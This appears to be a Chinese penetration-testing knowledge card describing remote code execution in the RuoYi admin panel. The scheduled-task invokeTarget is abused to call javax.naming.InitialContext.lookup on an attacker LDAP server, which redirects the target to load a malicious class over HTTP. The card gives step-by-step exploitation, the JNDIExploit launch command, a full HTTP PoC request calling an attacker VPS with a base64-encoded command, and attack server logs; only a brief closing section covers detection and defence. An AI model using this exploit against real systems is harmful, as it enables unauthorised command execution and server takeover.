---
id: web-java-rce-ruoyi-job-invoke-initialcontext-jndi-ldap-rce
title: RuoYi 定时任务调用目标字符串改用 javax.naming.InitialContext.lookup 触发 JNDI：LDAP ResourceRef 重定向到 HTTP 远程 class 执行命令
type: scenario
domain: web
path: web/java/rce
technique: ruoyi-job-invoke-initialcontext-jndi
aliases:
- 若依定时任务 JNDI
- InitialContext.lookup 定时任务
- RuoYi JNDI RCE
- JobInvokeUtil 调用 InitialContext
- JNDIExploit Basic Command Base64
- 若依 4.2 JNDI 利用
tags:
- java
- ruoyi
- quartz
- invoke-target
- jndi
- ldap
- jndi-exploit
- rce
- reflection
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V744
  verified_at: '2026-11-14T09:28:49+08:00'
  notes: 已对照原文与全部9图核对：snakeyaml 内存马加载失败（图01/02，jar 请求 200 但内存马跳回登录页）后改用 javax.naming.InitialContext.lookup('ldap://...')；图03 Dnslog 探测、图04 JNDIExploit-1.4-SNAPSHOT（LDAP 1389/HTTP 3456）LDAP ResourceRef 重定向到 http://vps:3456/Exploit*.class、图05 dnslog 记录、图06-08 Basic/Command/Base64 执行 ping 均与卡片一致。卡片补充的 /monitor/job/add 表单参数与 JNDIExploit 启动命令为 RuoYi/JNDIExploit 标准用法（原文仅截图表单，未给 HTTP 原文），属合理补全；PoC 中 base64 示例解码为 ping 123.dijitcp.dnslog.cn（截图子域为 dijtcp，随机子域占位，不影响）。原文仅提到目标为 4.2 属环境版本，未显式声明受影响区间，未设 affected_versions（正确）。与 snakeyaml 卡为同一反射入口但不同 sink/链，dedup_review 理由成立；dup-scan.json 无涉及本卡 pair。
---

## 一句话结论

RuoYi 后台定时任务把管理员填写的“调用目标字符串”交由 `JobInvokeUtil` 反射执行，snakeyaml/内存马路线在目标版本不可用时，可改成调用 `javax.naming.InitialContext.lookup('ldap://attacker/...')`，让应用进程主动发起 JNDI 查询；配合 JNDIExploit 的 LDAP ResourceRef 重定向到攻击者 HTTP 上的恶意 class，即可执行任意命令。

## 原理

- **入口仍是 invokeTarget 反射**：RuoYi 的定时任务把 `invokeTarget` 解析为 `类名.方法(参数)`，先查 Spring Bean，找不到则 `Class.forName(...).newInstance()` 后用反射调用指定方法，类名与方法均由后台用户控制（详见既有 snakeyaml 卡）。
- **改用 InitialContext 的原因**：原文在 RuoYi 4.2 环境上先用 `org.yaml.snakeyaml.Yaml.load(...)` 加载 yaml-payload 注入内存马，VPS 收到了 JAR 请求，但内存马访问被跳回登录页（该版本下公开内存马工具难以注入）。于是换用 `javax.naming.InitialContext.lookup('ldap://...')`：`InitialContext` 有公开无参构造，`lookup(String)` 接受一个字符串参数，恰好能被 `JobInvokeUtil` 的反射调用形式直接命中，由应用容器发起 JNDI 外连。
- **JNDI 链**：攻击者运行 JNDIExploit（如 1.4-SNAPSHOT）监听 LDAP 与 HTTP；RuoYi 的 `InitialContext.lookup` 请求 `ldap://vps:1389/Basic/Command/Base64/<base64命令>` 后，LDAP 端返回 ResourceRef，把引用指向 `http://vps:3456/Exploitxxxx.class`；老版本 JDK 允许从远程 codebase 加载类，加载时执行攻击者构造的静态/构造代码，完成命令执行。
- **为什么先测 Dnslog**：原文先用 `Basic/Dnslog/<子域>` 形式的 lookup 验证目标能否出网到 LDAP 与 DNS，观察到 JNDIExploit 收到 LDAP 查询、dnslog 收到解析记录后，再切换为 `Command/Base64` 执行命令（`ping <子域>` 验证成功）。
- **限制**：目标需要能主动外连 LDAP/HTTP；JDK 需允许远程 codebase（高版本 JDK 对 LDAP 远程 class 默认禁止，需要本地 classpath gadget）；RuoYi 4.7.2+ 对调用类加白名单后，`javax.naming.InitialContext` 这类类可能被拦截。

## 触发条件

- 拥有 RuoYi 后台定时任务管理权限（默认 admin 或具备 `monitor:job:*` 的角色）。
- RuoYi 版本的 invokeTarget 未实施调用类白名单（原文环境为 4.2；4.7.2 起增加白名单）。
- 目标 JVM 可出网访问攻击者的 LDAP 与 HTTP 服务；JDK 版本允许 JNDI 远程 codebase 加载（或存在可用的本地 factory/gadget）。
- classpath 中存在 `javax.naming.InitialContext`（JDK 自带）。

## 利用步骤

1. 登录 RuoYi 后台，打开“系统监控 → 定时任务 → 添加”，确认 invokeTarget 可编辑。
2. 启动 JNDIExploit：`java -jar JNDIExploit-1.4-SNAPSHOT.jar -i <vps> -l 1389 -p 3456`（LDAP 1389、HTTP 3456）。
3. 先验证出网：`invokeTarget=javax.naming.InitialContext.lookup('ldap://<vps>:1389/Basic/Dnslog/<随机子域>.dnslog.cn')`，运行任务，观察 JNDIExploit 日志出现 LDAP Query、dnslog 出现解析记录。
4. 切换为命令执行：把命令 base64 编码后填入 `Basic/Command/Base64/<base64>`，保存并立即执行任务；JNDIExploit 返回 ResourceRef 并把目标重定向到 `http://<vps>:3456/Exploit* .class`，目标加载后执行命令（原文用 `ping <子域>` 验证，DNS 与 JNDI 日志均收到请求）。
5. 命令执行通道建立后，再按需做上线、写文件或配合 DNS 回显取结果（见关联卡）。

## PoC

```http
POST /monitor/job/add HTTP/1.1
Host: target
Cookie: JSESSIONID=<admin 会话>
Content-Type: application/x-www-form-urlencoded

jobName=test&jobGroup=DEFAULT&invokeTarget=javax.naming.InitialContext.lookup('ldap://<vps>:1389/Basic/Command/Base64/cGluZyAxMjMuZGlqaXRjcC5kbnNsb2cuY24=')&cronExpression=0/10 * * * * ?&misfirePolicy=1&concurrent=0&status=0
```

```
# 原文验证用命令：命令 base64 后放入路径
javax.naming.InitialContext.lookup('ldap://<vps>/Basic/Command/Base64/cGlU...==')
```

JNDIExploit 侧观测（原文）：

```
[+] LDAP Server Start Listening on 1389...
[+] HTTP Server Start Listening on 3456...
[+] Sending LDAP ResourceRef result for Basic/Command/Base64/... with basic remote reference payload
[+] Send LDAP reference result for Basic/Command/Base64/... redirecting to http://<vps>:3456/Exploitxxxx.class
[+] New HTTP Request From /<target>:xxxxx  /Exploitxxxx.class
```

## 变体与关联

- 关联卡片：[[web-java-rce-ruoyi-job-invoke-target-reflection-snakeyaml]]（同一 invokeTarget 反射机制，走 SnakeYAML 远程 JAR 链；本卡是其 JNDI 变体，适用于 snakeyaml/内存马不可用的环境）。
- 变体：其它可反射调用的 JNDI 入口类（如带 String 参数且构造可用的 lookup 封装类）；或结合 ELProcessor 等白名单内危险方法（见 [[web-java-expression-invoketarget-whitelist-substring-elprocessor-el-rce]]）。
- 关联：命令无回显时用 DNS 外带取结果，见 [[pentest-c2-windows-blind-cmd-dns-hex-echo]]。

## 检测与防御

- 检测：定时任务 invokeTarget 中出现 `javax.naming`、`InitialContext`、`ldap://`、`rmi://` 等特征；应用服务器主动外连 LDAP/HTTP 陌生地址；JNDI 查询后紧跟远程 class 下载。
- 防御：升级 RuoYi 至启用调用类白名单的版本；限制后台定时任务权限；JVM 侧禁用 JNDI 远程 codebase（如 `com.sun.jndi.ldap.object.trustURLCodebase=false`），并限制服务器出站 LDAP/RMI。
